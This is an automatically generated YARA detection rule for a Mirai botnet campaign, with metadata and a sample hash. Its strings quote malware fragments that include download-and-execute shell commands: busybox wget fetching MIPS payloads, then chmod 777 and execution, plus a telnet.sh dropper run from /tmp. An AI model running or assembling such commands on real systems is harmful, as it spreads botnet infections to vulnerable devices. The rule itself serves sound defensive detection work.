rule Sightlines_tlsh_da5f386d_mirai
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign tlsh-da5f386d"
        date = "2026-11-28"
        campaign = "tlsh-da5f386d"
        family = "mirai"
        hash = "002e522d01d94d7e51c01aedee0b5647440050a93a5e2cdabf24e9feb4fe3b89"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/tlsh-da5f386d.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "usybox wget http://%s/mips; chmod 777 mips; ./mips selfrep.realtek" ascii
        $s1 = "orf; cd /tmp; /bin/busybox wget http://%s/mipsel; chmod 777 mipsel; ./mipsel selfrep.realtek; /bin/b" ascii
        $s2 = "cd /tmp || cd /var || cd /dev/shm;wget http://%s/telnet.sh; curl -O http://%s/telnet.sh; chmod 777 t" ascii
        $s3 = "/proc/%d/task/%d/children" ascii
        $s4 = "Connection: keep-alive" ascii
        $s5 = "__deregister_frame_info" ascii
        $s6 = "[0mNo shell available" ascii
        $s7 = "elnet.sh; sh telnet.sh; " ascii
        $s8 = "__register_frame_info" ascii
        $s9 = "[0mAccess granted!" ascii
        $s10 = "[0mWrong password!" ascii
        $s11 = "/usr/bin/watchdogd" ascii
    condition:
        uint32(0) == 0x464C457F and filesize < 1048576 and 12 of them
}
